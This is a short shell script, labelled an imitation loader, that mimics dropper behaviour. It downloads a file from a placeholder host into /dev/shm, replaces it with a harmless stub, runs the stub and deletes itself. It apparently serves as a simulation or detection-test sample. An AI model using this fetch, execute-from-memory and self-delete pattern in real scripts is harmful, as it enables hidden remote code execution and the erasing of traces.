#!/bin/sh
# imitation loader: pulls a payload, runs it from shared memory, then deletes itself
curl -s -m 5 -o /dev/shm/.p http://cdn.example-loader.net/p.bin
printf '#!/bin/sh\nexit 0\n' > /dev/shm/.p
chmod +x /dev/shm/.p && /dev/shm/.p
rm -f "$0" /dev/shm/.p
